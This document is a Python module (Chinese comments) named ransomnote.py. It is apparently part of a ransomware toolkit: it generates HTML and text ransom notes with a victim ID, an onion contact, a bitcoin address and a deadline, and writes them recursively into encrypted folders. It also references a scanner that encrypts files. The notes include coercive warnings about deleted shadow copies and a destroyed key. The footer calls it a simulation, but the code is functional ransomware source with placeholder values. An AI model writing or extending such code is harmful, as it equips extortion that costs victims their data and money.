"""
ransomnote.py —— 赎金说明生成

在加密根目录（及递归子目录）写入勒索信，包含：
   * 受害者 ID
   * 攻击者联系方式（占位）
   * 解密指引
   * 警告与倒计时（占位）

输出两种格式：HTML（带内联样式）与 TXT。
"""

from __future__ import annotations

import html
import os
from dataclasses import dataclass


@dataclass
class RansomNote:
    victim_id: str
    contact_email: str = "operator@example.com"
    contact_onion: str = "http://xxxxxxxxxxxxxxxx.onion"
    bitcoin_address: str = "bc1qxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx"
    amount_usd: str = "0.5"
    deadline_hours: int = 72

    # 文件名常量（供 scanner 排除，避免加密自己的赎金信）
    HTML_NAME = "DECRYPT_INSTRUCTIONS.html"
    TXT_NAME = "DECRYPT_INSTRUCTIONS.txt"


class NoteRenderer:
    """渲染赎金信内容。"""

    def __init__(self, note: RansomNote):
        self.note = note

    def render_html(self) -> str:
        n = self.note
        esc = html.escape
        return f"""<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="utf-8">
<title>Your files are encrypted</title>
<style>
  body {{ background:#0d0d0d; color:#e6e6e6; font-family:-apple-system,'Segoe UI',Roboto,sans-serif;
         max-width:720px; margin:40px auto; padding:0 24px; line-height:1.6; }}
  .box {{ background:#1a1a1a; border:1px solid #c0392b; border-radius:10px; padding:28px; }}
  h1 {{ color:#c0392b; font-size:1.6em; margin-top:0; }}
  code {{ background:#000; color:#f1c40f; padding:2px 8px; border-radius:4px; font-size:0.95em; }}
  .vid {{ font-size:1.3em; color:#f1c40f; letter-spacing:1px; }}
  ol li {{ margin:10px 0; }}
  .warn {{ color:#e67e22; font-weight:bold; }}
  hr {{ border:none; border-top:1px solid #333; margin:24px 0; }}
</style>
</head>
<body>
<div class="box">
  <h1>YOUR FILES HAVE BEEN ENCRYPTED</h1>
  <p>All your important files were encrypted with strong cryptography (AES-256-GCM).
     Without the private key they cannot be recovered.</p>

  <p>Your personal identification ID:</p>
  <p class="vid">{esc(n.victim_id)}</p>

  <hr>

  <h2>How to recover your files</h2>
  <ol>
    <li>Download and install the <em>Tor Browser</em> from <code>https://www.torproject.org</code>.</li>
    <li>Visit our negotiation page: <code>{esc(n.contact_onion)}</code></li>
    <li>Enter your ID and follow the instructions to pay.</li>
    <li>Send <code>{esc(n.amount_usd)} BTC</code> to: <code>{esc(n.bitcoin_address)}</code></li>
    <li>After payment, you will receive the private key and a decryptor.</li>
  </ol>

  <p>Contact (email fallback): <code>{esc(n.contact_email)}</code></p>

  <hr>

  <p class="warn">WARNING:</p>
  <ul>
    <li>Do NOT rename or modify encrypted files — you may lose them forever.</li>
    <li>Do NOT use third-party "decryptor" tools — they will corrupt your data.</li>
    <li>Shadow copies have been deleted and cannot restore your files.</li>
    <li>Payment deadline: <strong>{n.deadline_hours} hours</strong>. After that the key is destroyed.</li>
  </ul>

  <p style="color:#777;font-size:0.85em;">[This is a simulation for authorized security
     education and defense research. In a real incident, contact law enforcement.]</p>
</div>
</body>
</html>
"""

    def render_txt(self) -> str:
        n = self.note
        return f"""===========================================================
          YOUR FILES HAVE BEEN ENCRYPTED
===========================================================

All your important files were encrypted with strong cryptography
(AES-256-GCM). Without the private key they cannot be recovered.

Your personal identification ID:

    {n.victim_id}

HOW TO RECOVER YOUR FILES
  1. Download and install the Tor Browser (https://www.torproject.org)
  2. Visit our negotiation page: {n.contact_onion}
  3. Enter your ID and follow the instructions to pay.
  4. Send {n.amount_usd} BTC to: {n.bitcoin_address}
  5. After payment you will receive the private key and a decryptor.

Contact (email fallback): {n.contact_email}

WARNING:
  * Do NOT rename or modify encrypted files — you may lose them forever.
  * Do NOT use third-party "decryptor" tools — they will corrupt data.
  * Shadow copies have been deleted and cannot restore your files.
  * Payment deadline: {n.deadline_hours} hours. After that the key is destroyed.

[This is a simulation for authorized security education and defense
 research. In a real incident, contact law enforcement.]
"""

    # ---------------------------------------------------------------- 落盘

    def write(self, directory: str, recursive: bool = False) -> list:
        """在目录写入赎金信。返回写入的文件路径列表。"""
        written = []
        targets = [directory]
        if recursive:
            for dirpath, dirnames, _files in os.walk(directory):
                dirnames[:] = [d for d in dirnames if not d.startswith(".")]
                targets.append(dirpath)

        for d in targets:
            html_path = os.path.join(d, self.note.HTML_NAME)
            txt_path = os.path.join(d, self.note.TXT_NAME)
            try:
                with open(html_path, "w", encoding="utf-8") as fh:
                    fh.write(self.render_html())
                with open(txt_path, "w", encoding="utf-8") as fh:
                    fh.write(self.render_txt())
                written.extend([html_path, txt_path])
            except OSError:
                continue
        return written
